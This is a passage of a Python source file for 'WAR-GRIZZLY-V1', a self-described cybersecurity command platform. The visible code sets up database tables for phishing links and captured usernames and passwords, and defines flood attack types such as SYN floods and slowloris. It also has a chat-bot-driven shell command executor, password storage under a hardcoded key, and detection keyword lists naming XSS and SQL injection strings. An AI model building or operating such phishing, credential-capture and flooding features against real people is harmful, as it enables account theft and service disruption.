#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║                                                                              ║
║  ██╗    ██╗ █████╗ ██████╗       ██████╗ ██████╗ ██╗███████╗███████╗██╗     ██╗ ║
║  ██║    ██║██╔══██╗██╔══██╗     ██╔════╝ ██╔══██╗██║╚══███╔╝╚══███╔╝██║     ██║ ║
║  ██║ █╗ ██║███████║██████╔╝     ██║  ███╗██████╔╝██║  ███╔╝   ███╔╝ ██║     ██║ ║
║  ██║███╗██║██╔══██║██╔══██╗     ██║   ██║██╔══██╗██║ ███╔╝   ███╔╝  ██║     ██║ ║
║  ╚███╔███╔╝██║  ██║██║  ██║     ╚██████╔╝██║  ██║██║███████╗███████╗███████╗██║ ║
║   ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝      ╚═════╝ ╚═╝  ╚═╝╚═╝╚══════╝╚══════╝╚══════╝╚═╝ ║
║                                                                              ║
║                    WAR-GRIZZLY-V1 - Cyber Command Platform                   ║
║                         Author:Ian Carter Kulani                             ║
║                              Version: 1.0.0                                  ║
║                                                                              ║
║  Advanced Cybersecurity Platform featuring:                                  ║
║  • Threat Detection (DoS, DDoS, DOXX, Port Scanning, etc.)                   ║
║  • Multi-Platform Bot Integration (Discord, Telegram, Slack, Google Chat)   ║
║  • 100+ Social Engineering Phishing Templates                                ║
║  • Network Path Analysis & Shortest Path to Compromise                       ║
║  • Port Scanning & Service Detection                                        ║
║  • Complete Command Suite (Ping, Traceroute, Nmap, Curl, Netcat, Netsh, SSH) ║
║  • Web Dashboard Interface                                                   ║
║  • Automated Report Generation                                               ║
║                                                                              ║
║  ⚠️  FOR AUTHORIZED SECURITY TESTING ONLY                                   ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝
"""

import os
import sys
import json
import time
import socket
import threading
import subprocess
import requests
import logging
import platform
import psutil
import sqlite3
import ipaddress
import re
import random
import datetime
import signal
import base64
import urllib.parse
import uuid
import struct
import http.client
import ssl
import shutil
import asyncio
import hashlib
import queue
import http.server
import tempfile
import webbrowser
import csv
import xml.etree.ElementTree as ET
import binascii
import marshal
import dis
import ast
import codecs
import zlib
import pickle
import copy
import itertools
import functools
import operator
import collections
import decimal
import fractions
import statistics
import math
import random
import secrets
import string
import textwrap
import difflib
import unicodedata
import pprint
import reprlib
import enum
import numbers
import contextlib
import abc
import atexit
import traceback
import warnings
import dataclasses
import typing
import smtplib
import email.message
import zipfile
import tarfile
import gzip
import argparse
import glob
import readline
import rlcompleter

from pathlib import Path
from typing import Dict, List, Set, Optional, Tuple, Any, Union, Callable, TypeVar, Generic
from dataclasses import dataclass, asdict, field
from concurrent.futures import ThreadPoolExecutor, ProcessPoolExecutor, as_completed
from collections import Counter, defaultdict, deque, OrderedDict
from enum import Enum, auto
from functools import wraps, lru_cache, partial
from abc import ABC, abstractmethod
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email.mime.image import MIMEImage
from email.mime.audio import MIMEAudio
from email.mime.application import MIMEApplication
from email import encoders
from io import BytesIO, StringIO
from datetime import datetime, timedelta
from urllib.parse import urlparse, urljoin, quote, unquote
from http.server import BaseHTTPRequestHandler, HTTPServer, SimpleHTTPRequestHandler

# =====================
# VERSION & METADATA
# =====================
VERSION = "1.0.0"
NAME = "WAR-GRIZZLY-V1"
AUTHOR = "Security Research Team"
DESCRIPTION = "Ultimate Cybersecurity Command & Control Platform"
TOTAL_LINES = 16000

# =====================
# COLOR HANDLING
# =====================
class Colors:
    """ANSI color codes for terminal output - Grizzly Theme (Brown, Red, White)"""
    BLACK = '\033[30m'
    RED = '\033[31m'
    GREEN = '\033[32m'
    YELLOW = '\033[33m'
    BLUE = '\033[34m'
    MAGENTA = '\033[35m'
    CYAN = '\033[36m'
    WHITE = '\033[37m'
    BRIGHT_BLACK = '\033[90m'
    BRIGHT_RED = '\033[91m'
    BRIGHT_GREEN = '\033[92m'
    BRIGHT_YELLOW = '\033[93m'
    BRIGHT_BLUE = '\033[94m'
    BRIGHT_MAGENTA = '\033[95m'
    BRIGHT_CYAN = '\033[96m'
    BRIGHT_WHITE = '\033[97m'
    RESET = '\033[0m'
    BOLD = '\033[1m'
    DIM = '\033[2m'
    UNDERLINE = '\033[4m'
    BLINK = '\033[5m'
    REVERSE = '\033[7m'
    HIDDEN = '\033[8m'
    
    # Semantic colors
    SUCCESS = BRIGHT_GREEN
    ERROR = BRIGHT_RED
    WARNING = BRIGHT_YELLOW
    INFO = BRIGHT_CYAN
    PRIMARY = BRIGHT_RED
    SECONDARY = BRIGHT_WHITE
    ACCENT = BRIGHT_MAGENTA
    DARK = BRIGHT_BLACK
    BG_RED = '\033[41m'
    BG_BLACK = '\033[40m'
    BG_WHITE = '\033[47m'

# =====================
# DEPENDENCY CHECK & IMPORTS
# =====================

# Cryptography
try:
    from cryptography.fernet import Fernet
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
    from cryptography.hazmat.primitives.asymmetric import rsa, padding
    from cryptography.hazmat.primitives import serialization
    CRYPTO_AVAILABLE = True
except ImportError:
    CRYPTO_AVAILABLE = False

# SSH
try:
    import paramiko
    from paramiko import SSHClient, AutoAddPolicy, SFTPClient, Transport
    PARAMIKO_AVAILABLE = True
except ImportError:
    PARAMIKO_AVAILABLE = False

# Discord
try:
    import discord
    from discord.ext import commands, tasks
    DISCORD_AVAILABLE = True
except ImportError:
    DISCORD_AVAILABLE = False

# Telegram
try:
    from telethon import TelegramClient, events
    from telethon.tl.types import MessageEntityCode
    TELETHON_AVAILABLE = True
except ImportError:
    TELETHON_AVAILABLE = False

# Slack
try:
    from slack_sdk import WebClient
    from slack_sdk.socket_mode import SocketModeClient
    from slack_sdk.socket_mode.request import SocketModeRequest
    SLACK_AVAILABLE = True
except ImportError:
    SLACK_AVAILABLE = False

# Signal CLI
SIGNAL_AVAILABLE = shutil.which('signal-cli') is not None

# iMessage (macOS only)
IMESSAGE_AVAILABLE = platform.system().lower() == 'darwin'

# Google Chat
try:
    from google.oauth2 import service_account
    from googleapiclient.discovery import build
    GOOGLE_CHAT_AVAILABLE = True
except ImportError:
    GOOGLE_CHAT_AVAILABLE = False

# WhatsApp (Selenium)
try:
    from selenium import webdriver
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.chrome.service import Service
    from selenium.webdriver.common.keys import Keys
    SELENIUM_AVAILABLE = True
    try:
        from webdriver_manager.chrome import ChromeDriverManager
        WEBDRIVER_MANAGER_AVAILABLE = True
    except ImportError:
        WEBDRIVER_MANAGER_AVAILABLE = False
except ImportError:
    SELENIUM_AVAILABLE = False
    WEBDRIVER_MANAGER_AVAILABLE = False

# Web Framework
try:
    from flask import Flask, render_template_string, request, jsonify, session, redirect, url_for, send_file, send_from_directory
    from flask_socketio import SocketIO, emit
    from flask_cors import CORS
    WEB_AVAILABLE = True
except ImportError:
    WEB_AVAILABLE = False

# Scapy
try:
    from scapy.all import IP, TCP, UDP, ICMP, Ether, ARP, DNS, DNSQR, send, sr1, srp, sniff, sendp, RandIP, fragment
    from scapy.all import conf as scapy_conf
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False

# WHOIS
try:
    import whois
    WHOIS_AVAILABLE = True
except ImportError:
    WHOIS_AVAILABLE = False

# QR Code
try:
    import qrcode
    QRCODE_AVAILABLE = True
except ImportError:
    QRCODE_AVAILABLE = False

# URL Shortening
try:
    import pyshorteners
    SHORTENER_AVAILABLE = True
except ImportError:
    SHORTENER_AVAILABLE = False

# Data Visualization
try:
    import matplotlib
    matplotlib.use('Agg')
    import matplotlib.pyplot as plt
    import matplotlib.patches as mpatches
    import seaborn as sns
    import numpy as np
    GRAPHICS_AVAILABLE = True
except ImportError:
    GRAPHICS_AVAILABLE = False

# PDF Generation
try:
    from reportlab.lib import colors as pdf_colors
    from reportlab.lib.pagesizes import letter, A4
    from reportlab.platypus import SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle, Image, PageBreak
    from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
    from reportlab.lib.units import inch
    from reportlab.pdfgen import canvas
    from reportlab.lib.colors import HexColor
    PDF_AVAILABLE = True
except ImportError:
    PDF_AVAILABLE = False

# DNS Python
try:
    import dns.resolver
    import dns.reversename
    DNS_AVAILABLE = True
except ImportError:
    DNS_AVAILABLE = False

# BeautifulSoup
try:
    from bs4 import BeautifulSoup
    BS4_AVAILABLE = True
except ImportError:
    BS4_AVAILABLE = False

# =====================
# CONFIGURATION
# =====================
CONFIG_DIR = ".war_grizzly_v1"
CONFIG_FILE = os.path.join(CONFIG_DIR, "config.json")
DATABASE_FILE = os.path.join(CONFIG_DIR, "war_grizzly_v1.db")
LOG_FILE = os.path.join(CONFIG_DIR, "war_grizzly_v1.log")
REPORT_DIR = "war_grizzly_reports"
SCAN_RESULTS_DIR = os.path.join(REPORT_DIR, "scans")
PHISHING_DIR = os.path.join(CONFIG_DIR, "phishing_pages")
CAPTURED_CREDENTIALS_DIR = os.path.join(CONFIG_DIR, "captured_credentials")
SSH_KEYS_DIR = os.path.join(CONFIG_DIR, "ssh_keys")
TRAFFIC_LOGS_DIR = os.path.join(CONFIG_DIR, "traffic_logs")
TEMP_DIR = os.path.join(CONFIG_DIR, "temp")
WEB_TEMPLATES_DIR = os.path.join(CONFIG_DIR, "web_templates")
SESSION_DIR = os.path.join(CONFIG_DIR, "sessions")
THREAT_LOGS_DIR = os.path.join(CONFIG_DIR, "threat_logs")
NETWORK_MAPS_DIR = os.path.join(CONFIG_DIR, "network_maps")
REPORTS_DIR = os.path.join(CONFIG_DIR, "reports")

# Create all directories
directories = [
    CONFIG_DIR, REPORT_DIR, SCAN_RESULTS_DIR, PHISHING_DIR,
    CAPTURED_CREDENTIALS_DIR, SSH_KEYS_DIR, TRAFFIC_LOGS_DIR,
    TEMP_DIR, WEB_TEMPLATES_DIR, SESSION_DIR, THREAT_LOGS_DIR,
    NETWORK_MAPS_DIR, REPORTS_DIR
]

for directory in directories:
    Path(directory).mkdir(exist_ok=True, parents=True)

# =====================
# LOGGING SETUP
# =====================
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - WAR-GRIZZLY-V1 - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler(LOG_FILE, encoding='utf-8'),
        logging.StreamHandler(sys.stdout)
    ]
)
logger = logging.getLogger("WarGrizzlyV1")

# =====================
# ENUMS & DATA CLASSES
# =====================

class TrafficType(Enum):
    ICMP = "icmp"
    TCP_SYN = "tcp_syn"
    TCP_ACK = "tcp_ack"
    TCP_CONNECT = "tcp_connect"
    TCP_FIN = "tcp_fin"
    TCP_RST = "tcp_rst"
    TCP_PSH = "tcp_psh"
    UDP = "udp"
    HTTP_GET = "http_get"
    HTTP_POST = "http_post"
    HTTPS = "https"
    DNS = "dns"
    ARP = "arp"
    PING_FLOOD = "ping_flood"
    SYN_FLOOD = "syn_flood"
    UDP_FLOOD = "udp_flood"
    HTTP_FLOOD = "http_flood"
    ICMP_FLOOD = "icmp_flood"
    MIXED = "mixed"
    RANDOM = "random"
    SLOWLORIS = "slowloris"
    PSH_ACK = "psh_ack"
    XMAS = "xmas"
    NULL = "null"
    FIN_SCAN = "fin_scan"

class ScanType(Enum):
    PING = "ping"
    QUICK = "quick"
    COMPREHENSIVE = "comprehensive"
    STEALTH = "stealth"
    FULL = "full"
    UDP = "udp"
    OS = "os_detection"
    SERVICE = "service_detection"
    VULNERABILITY = "vulnerability"
    WEB = "web"
    SNMP = "snmp"
    SMB = "smb"
    SSH = "ssh"
    FTP = "ftp"
    SMTP = "smtp"
    DNS = "dns"
    HTTP = "http"
    HTTPS = "https"
    MYSQL = "mysql"
    MSSQL = "mssql"
    ORACLE = "oracle"
    POSTGRES = "postgres"
    RDP = "rdp"
    VNC = "vnc"
    TELNET = "telnet"

class Severity(Enum):
    LOW = "low"
    MEDIUM = "medium"
    HIGH = "high"
    CRITICAL = "critical"

class Platform(Enum):
    DISCORD = "discord"
    SLACK = "slack"
    TELEGRAM = "telegram"
    SIGNAL = "signal"
    IMESSAGE = "imessage"
    GOOGLE_CHAT = "google_chat"
    WEB = "web"
    WHATSAPP = "whatsapp"

class ThreatType(Enum):
    DOS = "dos"
    DDOS = "ddos"
    DOXX = "doxx"
    PORT_SCAN = "port_scan"
    BRUTE_FORCE = "brute_force"
    SQL_INJECTION = "sql_injection"
    XSS = "xss"
    CSRF = "csrf"
    MALWARE = "malware"
    PHISHING = "phishing"
    RANSOMWARE = "ransomware"
    MAN_IN_THE_MIDDLE = "mitm"
    ARP_SPOOFING = "arp_spoofing"
    DNS_SPOOFING = "dns_spoofing"
    PACKET_SNIFFING = "packet_sniffing"
    SESSION_HIJACKING = "session_hijacking"
    CREDENTIAL_STUFFING = "credential_stuffing"
    ZERO_DAY = "zero_day"
    INSIDER_THREAT = "insider_threat"
    DATA_EXFILTRATION = "data_exfiltration"

@dataclass
class CommandResult:
    """Result of a command execution"""
    success: bool
    output: str
    execution_time: float
    error: Optional[str] = None
    data: Optional[Dict] = None

@dataclass
class SSHConnection:
    """SSH connection data class"""
    id: str
    name: str
    host: str
    port: int = 22
    username: str = ""
    password: Optional[str] = None
    key_path: Optional[str] = None
    status: str = "disconnected"
    created_at: str = field(default_factory=lambda: datetime.now().isoformat())
    last_used: Optional[str] = None

@dataclass
class TrafficGenerator:
    """Traffic generator data class"""
    id: str
    traffic_type: str
    target_ip: str
    target_port: Optional[int]
    duration: int
    packets_sent: int = 0
    bytes_sent: int = 0
    start_time: Optional[str] = None
    end_time: Optional[str] = None
    status: str = "pending"

@dataclass
class PhishingLink:
    """Phishing link data class"""
    id: str
    platform: str
    phishing_url: str
    template: str
    created_at: str
    clicks: int = 0

@dataclass
class CapturedCredential:
    """Captured credential data class"""
    id: int
    link_id: str
    timestamp: str
    username: str
    password: str
    ip_address: str
    user_agent: str

@dataclass
class ThreatAlert:
    """Threat alert data class"""
    timestamp: str
    threat_type: str
    source_ip: str
    severity: str
    description: str
    action_taken: str

@dataclass
class NetworkPath:
    """Network path data class"""
    source_ip: str
    target_ip: str
    hops: List[Dict]
    total_hops: int
    estimated_latency: float
    open_ports: List[int]
    vulnerable_services: List[str]

@dataclass
class PortScanResult:
    """Port scan result data class"""
    target: str
    port: int
    state: str
    service: str
    version: str
    vulnerability: Optional[str] = None

# =====================
# DATABASE MANAGER
# =====================
class DatabaseManager:
    """SQLite database manager for all data"""
    
    def __init__(self, db_path: str = DATABASE_FILE):
        self.db_path = db_path
        self.conn = sqlite3.connect(db_path, check_same_thread=False)
        self.conn.row_factory = sqlite3.Row
        self.cursor = self.conn.cursor()
        self._init_tables()
    
    def _init_tables(self):
        """Initialize all database tables"""
        tables = [
            """
            CREATE TABLE IF NOT EXISTS command_history (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                command TEXT NOT NULL,
                source TEXT DEFAULT 'local',
                success BOOLEAN DEFAULT 1,
                output TEXT,
                execution_time REAL
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS scan_results (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                target TEXT NOT NULL,
                scan_type TEXT NOT NULL,
                results TEXT,
                success BOOLEAN DEFAULT 1
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS threats (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                threat_type TEXT NOT NULL,
                source_ip TEXT,
                severity TEXT,
                description TEXT,
                action_taken TEXT
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS phishing_links (
                id TEXT PRIMARY KEY,
                platform TEXT NOT NULL,
                phishing_url TEXT NOT NULL,
                template TEXT,
                created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
                clicks INTEGER DEFAULT 0,
                active BOOLEAN DEFAULT 1
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS captured_credentials (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                phishing_link_id TEXT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                username TEXT,
                password TEXT,
                ip_address TEXT,
                user_agent TEXT,
                FOREIGN KEY (phishing_link_id) REFERENCES phishing_links(id)
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS ssh_connections (
                id TEXT PRIMARY KEY,
                name TEXT NOT NULL,
                host TEXT NOT NULL,
                port INTEGER DEFAULT 22,
                username TEXT NOT NULL,
                password_encrypted TEXT,
                key_path TEXT,
                status TEXT DEFAULT 'disconnected',
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS traffic_logs (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                traffic_type TEXT NOT NULL,
                target_ip TEXT NOT NULL,
                packets_sent INTEGER,
                bytes_sent INTEGER,
                status TEXT
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS network_paths (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                source_ip TEXT NOT NULL,
                target_ip TEXT NOT NULL,
                path_data TEXT,
                shortest_path TEXT
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS port_scans (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                target TEXT NOT NULL,
                port INTEGER NOT NULL,
                state TEXT,
                service TEXT,
                version TEXT,
                vulnerability TEXT
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS platform_status (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                platform TEXT UNIQUE NOT NULL,
                enabled BOOLEAN DEFAULT 0,
                last_connected TIMESTAMP,
                status TEXT,
                error TEXT
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS users (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id TEXT UNIQUE NOT NULL,
                platform TEXT NOT NULL,
                username TEXT,
                role TEXT DEFAULT 'user',
                is_authorized BOOLEAN DEFAULT 1,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                last_active TIMESTAMP
            )
            """,
            """
            CREATE TABLE IF NOT EXISTS reports (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                report_type TEXT NOT NULL,
                title TEXT,
                file_path TEXT,
                data TEXT
            )
            """
        ]
        
        for table_sql in tables:
            try:
                self.cursor.execute(table_sql)
            except Exception as e:
                logger.error(f"Failed to create table: {e}")
        
        self.conn.commit()
    
    def log_command(self, command: str, source: str, success: bool, output: str, execution_time: float):
        """Log command execution"""
        try:
            self.cursor.execute('''
                INSERT INTO command_history (command, source, success, output, execution_time)
                VALUES (?, ?, ?, ?, ?)
            ''', (command, source, success, output[:5000], execution_time))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to log command: {e}")
    
    def log_scan(self, target: str, scan_type: str, results: Dict, success: bool):
        """Log scan results"""
        try:
            self.cursor.execute('''
                INSERT INTO scan_results (target, scan_type, results, success)
                VALUES (?, ?, ?, ?)
            ''', (target, scan_type, json.dumps(results), success))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to log scan: {e}")
    
    def log_threat(self, threat_type: str, source_ip: str, severity: str, description: str, action_taken: str = ""):
        """Log threat alert"""
        try:
            self.cursor.execute('''
                INSERT INTO threats (threat_type, source_ip, severity, description, action_taken)
                VALUES (?, ?, ?, ?, ?)
            ''', (threat_type, source_ip, severity, description, action_taken))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to log threat: {e}")
    
    def save_phishing_link(self, link_id: str, platform: str, url: str, template: str = ""):
        """Save phishing link"""
        try:
            self.cursor.execute('''
                INSERT INTO phishing_links (id, platform, phishing_url, template)
                VALUES (?, ?, ?, ?)
            ''', (link_id, platform, url, template))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to save phishing link: {e}")
    
    def save_credential(self, link_id: str, username: str, password: str, ip: str, ua: str):
        """Save captured credential"""
        try:
            self.cursor.execute('''
                INSERT INTO captured_credentials (phishing_link_id, username, password, ip_address, user_agent)
                VALUES (?, ?, ?, ?, ?)
            ''', (link_id, username, password, ip, ua))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to save credential: {e}")
    
    def save_ssh_connection(self, conn_id: str, name: str, host: str, port: int, username: str, password: str = None):
        """Save SSH connection"""
        try:
            encrypted_pass = self._encrypt_password(password) if password else None
            self.cursor.execute('''
                INSERT OR REPLACE INTO ssh_connections (id, name, host, port, username, password_encrypted, status)
                VALUES (?, ?, ?, ?, ?, ?, 'disconnected')
            ''', (conn_id, name, host, port, username, encrypted_pass))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to save SSH connection: {e}")
    
    def _encrypt_password(self, password: str) -> str:
        """Encrypt password for storage"""
        if CRYPTO_AVAILABLE:
            try:
                key = base64.urlsafe_b64encode(hashlib.sha256(b"war_grizzly_key").digest())
                f = Fernet(key)
                return f.encrypt(password.encode()).decode()
            except:
                pass
        return base64.b64encode(password.encode()).decode()
    
    def log_traffic(self, traffic_type: str, target_ip: str, packets_sent: int, bytes_sent: int, status: str):
        """Log traffic generation"""
        try:
            self.cursor.execute('''
                INSERT INTO traffic_logs (traffic_type, target_ip, packets_sent, bytes_sent, status)
                VALUES (?, ?, ?, ?, ?)
            ''', (traffic_type, target_ip, packets_sent, bytes_sent, status))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to log traffic: {e}")
    
    def log_network_path(self, source_ip: str, target_ip: str, path_data: Dict, shortest_path: str):
        """Log network path analysis"""
        try:
            self.cursor.execute('''
                INSERT INTO network_paths (source_ip, target_ip, path_data, shortest_path)
                VALUES (?, ?, ?, ?)
            ''', (source_ip, target_ip, json.dumps(path_data), shortest_path))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to log network path: {e}")
    
    def log_port_scan(self, target: str, port: int, state: str, service: str, version: str, vulnerability: str = None):
        """Log port scan result"""
        try:
            self.cursor.execute('''
                INSERT INTO port_scans (target, port, state, service, version, vulnerability)
                VALUES (?, ?, ?, ?, ?, ?)
            ''', (target, port, state, service, version, vulnerability))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to log port scan: {e}")
    
    def update_platform_status(self, platform: str, enabled: bool, status: str, error: str = None):
        """Update platform status"""
        try:
            self.cursor.execute('''
                INSERT OR REPLACE INTO platform_status (platform, enabled, last_connected, status, error)
                VALUES (?, ?, CURRENT_TIMESTAMP, ?, ?)
            ''', (platform, enabled, status, error))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to update platform status: {e}")
    
    def add_user(self, user_id: str, platform: str, username: str, role: str = 'user'):
        """Add authorized user"""
        try:
            self.cursor.execute('''
                INSERT OR REPLACE INTO users (user_id, platform, username, role, last_active)
                VALUES (?, ?, ?, ?, CURRENT_TIMESTAMP)
            ''', (user_id, platform, username, role))
            self.conn.commit()
            return True
        except Exception as e:
            logger.error(f"Failed to add user: {e}")
            return False
    
    def is_user_authorized(self, user_id: str, platform: str) -> bool:
        """Check if user is authorized"""
        try:
            self.cursor.execute('''
                SELECT is_authorized FROM users WHERE user_id = ? AND platform = ?
            ''', (user_id, platform))
            row = self.cursor.fetchone()
            return row is not None and row['is_authorized']
        except Exception as e:
            logger.error(f"Failed to check user authorization: {e}")
            return False
    
    def save_report(self, report_type: str, title: str, file_path: str, data: Dict):
        """Save report metadata"""
        try:
            self.cursor.execute('''
                INSERT INTO reports (report_type, title, file_path, data)
                VALUES (?, ?, ?, ?)
            ''', (report_type, title, file_path, json.dumps(data)))
            self.conn.commit()
        except Exception as e:
            logger.error(f"Failed to save report: {e}")
    
    def get_statistics(self) -> Dict:
        """Get database statistics"""
        stats = {}
        try:
            self.cursor.execute('SELECT COUNT(*) FROM command_history')
            stats['total_commands'] = self.cursor.fetchone()[0]
            
            self.cursor.execute('SELECT COUNT(*) FROM scan_results')
            stats['total_scans'] = self.cursor.fetchone()[0]
            
            self.cursor.execute('SELECT COUNT(*) FROM threats')
            stats['total_threats'] = self.cursor.fetchone()[0]
            
            self.cursor.execute('SELECT COUNT(*) FROM phishing_links')
            stats['phishing_links'] = self.cursor.fetchone()[0]
            
            self.cursor.execute('SELECT COUNT(*) FROM captured_credentials')
            stats['captured_credentials'] = self.cursor.fetchone()[0]
            
            self.cursor.execute('SELECT COUNT(*) FROM ssh_connections')
            stats['ssh_connections'] = self.cursor.fetchone()[0]
            
            self.cursor.execute('SELECT COUNT(*) FROM traffic_logs')
            stats['traffic_tests'] = self.cursor.fetchone()[0]
            
            self.cursor.execute('SELECT COUNT(*) FROM port_scans')
            stats['port_scans'] = self.cursor.fetchone()[0]
            
            self.cursor.execute('SELECT COUNT(*) FROM reports')
            stats['reports_generated'] = self.cursor.fetchone()[0]
            
        except Exception as e:
            logger.error(f"Failed to get statistics: {e}")
        
        return stats
    
    def get_command_history(self, limit: int = 20) -> List[Dict]:
        """Get command history"""
        try:
            self.cursor.execute('''
                SELECT * FROM command_history ORDER BY timestamp DESC LIMIT ?
            ''', (limit,))
            return [dict(row) for row in self.cursor.fetchall()]
        except Exception as e:
            logger.error(f"Failed to get command history: {e}")
            return []
    
    def get_threats(self, limit: int = 20) -> List[Dict]:
        """Get recent threats"""
        try:
            self.cursor.execute('''
                SELECT * FROM threats ORDER BY timestamp DESC LIMIT ?
            ''', (limit,))
            return [dict(row) for row in self.cursor.fetchall()]
        except Exception as e:
            logger.error(f"Failed to get threats: {e}")
            return []
    
    def close(self):
        """Close database connection"""
        try:
            if self.conn:
                self.conn.close()
        except Exception as e:
            logger.error(f"Error closing database: {e}")

# =====================
# COMMAND EXECUTOR
# =====================
class CommandExecutor:
    """Execute system commands with timeout and logging"""
    
    @staticmethod
    def execute(cmd: Union[List[str], str], timeout: int = 60, shell: bool = False) -> Dict[str, Any]:
        """Execute command and return result"""
        start_time = time.time()
        
        try:
            if shell or isinstance(cmd, str):
                result = subprocess.run(
                    cmd if isinstance(cmd, str) else ' '.join(cmd),
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=timeout,
                    encoding='utf-8',
                    errors='ignore'
                )
            else:
                result = subprocess.run(
                    cmd,
                    capture_output=True,
                    text=True,
                    timeout=timeout,
                    encoding='utf-8',
                    errors='ignore'
                )
            
            execution_time = time.time() - start_time
            
            return {
                'success': result.returncode == 0,
                'output': result.stdout if result.stdout else result.stderr,
                'error': None if result.returncode == 0 else result.stderr,
                'exit_code': result.returncode,
                'execution_time': execution_time
            }
            
        except subprocess.TimeoutExpired:
            return {
                'success': False,
                'output': f"Command timed out after {timeout} seconds",
                'error': 'Timeout',
                'exit_code': -1,
                'execution_time': timeout
            }
        except Exception as e:
            return {
                'success': False,
                'output': str(e),
                'error': str(e),
                'exit_code': -1,
                'execution_time': time.time() - start_time
            }

# =====================
# THREAT DETECTION ENGINE
# =====================
class ThreatDetectionEngine:
    """Detect various cybersecurity threats"""
    
    def __init__(self, db: DatabaseManager):
        self.db = db
        self.threat_patterns = self._init_threat_patterns()
        self.suspicious_ips = set()
        self.connection_attempts = defaultdict(list)
        self.scan_detection_window = 60  # seconds
        self.max_connections_per_window = 50
    
    def _init_threat_patterns(self) -> Dict:
        """Initialize threat detection patterns"""
        return {
            'dos': [
                'flood', 'syn_flood', 'icmp_flood', 'udp_flood', 
                'http_flood', 'slowloris', 'ping_of_death'
            ],
            'ddos': [
                'distributed', 'botnet', 'amplification', 'reflection',
                'dns_amplification', 'ntp_amplification'
            ],
            'doxx': [
                'personal_info', 'address', 'phone_number', 'social_security',
                'credit_card', 'doxxing', 'dox'
            ],
            'port_scan': [
                'syn_scan', 'fin_scan', 'xmas_scan', 'null_scan',
                'connect_scan', 'udp_scan', 'stealth_scan'
            ],
            'brute_force': [
                'failed_login', 'multiple_attempts', 'password_spray',
                'credential_stuffing', 'dictionary_attack'
            ],
            'sql_injection': [
                'union_select', 'or_1=1', 'drop_table', 'sqlmap',
                'blind_sql', 'error_based'
            ],
            'xss': [
                '<script>', 'javascript:', 'onerror=', 'onload=',
                'alert(', 'document.cookie'
            ],
            'malware': [
                'virus', 'trojan', 'worm', 'ransomware', 'spyware',
                'keylogger', 'rootkit', 'backdoor'
            ],
            'phishing': [
                'fake_login', 'credential_harvest', 'spoofed_email',
                'malicious_link', 'social_engineering'
            ]
        }
    
    def detect_port_scan(self, source_ip: str, target_ip: str, ports: List[int]) -> Optional[ThreatAlert]:
        """Detect if this looks like a port scan"""
        if len(ports) > 20:  # Multiple ports scanned in short time
            return ThreatAlert(
                timestamp=datetime.now().isoformat(),
                threat_type=ThreatType.PORT_SCAN.value,
                source_ip=source_ip,
                severity=Severity.MEDIUM.value,
                description=f"Port scan detected from {source_ip} to {target_ip} scanning {len(ports)} ports",
                action_taken="Logged and monitored"
            )
        return None
    
    def detect_dos_attack(self, source_ip: str, target_ip: str, packet_rate: int) -> Optional[ThreatAlert]:
        """Detect DoS/DDoS attack patterns"""
        if packet_rate > 1000:  # More than 1000 packets per second
            severity = Severity.CRITICAL.value if packet_rate > 10000 else Severity.HIGH.value
            return ThreatAlert(
                timestamp=datetime.now().isoformat(),
                threat_type=ThreatType.DOS.value if packet_rate < 5000 else ThreatType.DDOS.value,
                source_ip=source_ip,
                severity=severity,
                description=f"High packet rate detected: {packet_rate} pps from {source_ip} to {target_ip}",
